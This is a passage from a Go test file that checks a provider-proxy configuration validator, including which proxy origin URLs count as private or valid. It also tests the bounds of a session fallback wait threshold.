			case "management_key_ref":
				q.ManagementKeyRef = "plain"
			case "providers.codex":
				q.Providers = map[string]string{"codex": "unknown"}
			default:
				q.Providers = map[string]string{strings.TrimPrefix(field, "providers."): "direct"}
			}
			err := q.Validate()
			if ve, ok := errors.AsType[ValidationError](err); !ok || ve.Path != "provider_proxy."+field {
				t.Fatalf("Validate() error = %v, want ValidationError path %q", err, "provider_proxy."+field)
			}
			full := cfg
			full.ProviderProxy = q
			wrapErr := full.Validate()
			if wrapped, ok := errors.AsType[ValidationError](wrapErr); !ok || wrapped.Path != "provider_proxy."+field ||
				!strings.Contains(wrapErr.Error(), "validate provider proxy:") {
				t.Fatalf(
					"Config.Validate() error = %v, want wrapped ValidationError path %q",
					wrapErr,
					"provider_proxy."+field,
				)
			}
		})
	}
	for _, tc := range []struct {
		name           string
		url            string
		private, valid bool
	}{
		{"Should allow localhost HTTP", "http://localhost", false, true},
		{"Should allow IPv6 loopback HTTP", "http://[::1]:8317", false, true},
		{"Should allow private IPv4 HTTP with private flag", "http://192.168.0.10", true, true},
		{"Should allow public HTTPS", "https://example.org", false, true},
		{"Should reject public hostname HTTP", "http://example.org", false, false},
		{"Should reject public IPv4 HTTP", "http://8.8.8.8", false, false},
		{"Should reject userinfo in HTTPS origin", "https://name@example.org", false, false},
		{"Should reject path in HTTPS origin", "https://example.org/path", false, false},
		{"Should reject query in HTTPS origin", "https://example.org?q", false, false},
		{"Should reject fragment in HTTPS origin", "https://example.org#frag", false, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if private, valid := ProviderProxyOrigin(tc.url); private != tc.private || valid != tc.valid {
				t.Errorf(
					"ProviderProxyOrigin(%q) = (%v, %v), want (%v, %v)",
					tc.url,
					private,
					valid,
					tc.private,
					tc.valid,
				)
			}
		})
	}
}

func TestSessionProviderFallbackConfig(t *testing.T) {
	t.Parallel()
	t.Run("Should preserve the threshold when an overlay disables limit fallback", func(t *testing.T) {
		t.Parallel()
		cfg := defaultSessionConfig()
		if !cfg.ProviderFallback.OnLimit || cfg.ProviderFallback.MinWait != 15*time.Minute {
			t.Fatalf("defaults = %+v", cfg.ProviderFallback)
		}
		sessionOverlay{ProviderFallback: sessionProviderFallbackOverlay{OnLimit: new(false)}}.Apply(&cfg)
		if cfg.ProviderFallback.OnLimit || cfg.ProviderFallback.MinWait != 15*time.Minute {
			t.Fatalf("overlay = %+v", cfg.ProviderFallback)
		}
	})
	t.Run("Should accept only thresholds from one minute to one day", func(t *testing.T) {
		t.Parallel()
		waits := []time.Duration{0, time.Minute - time.Second, time.Minute, 24 * time.Hour, 24*time.Hour + time.Second}
		for _, wait := range waits {
			cfg := defaultSessionConfig()
			sessionOverlay{ProviderFallback: sessionProviderFallbackOverlay{MinWait: &wait}}.Apply(&cfg)
			valid := wait >= time.Minute && wait <= 24*time.Hour
			if err := cfg.Validate(); (err == nil) != valid {
				t.Fatalf("Validate(%s) = %v", wait, err)
			}
		}
	})
}
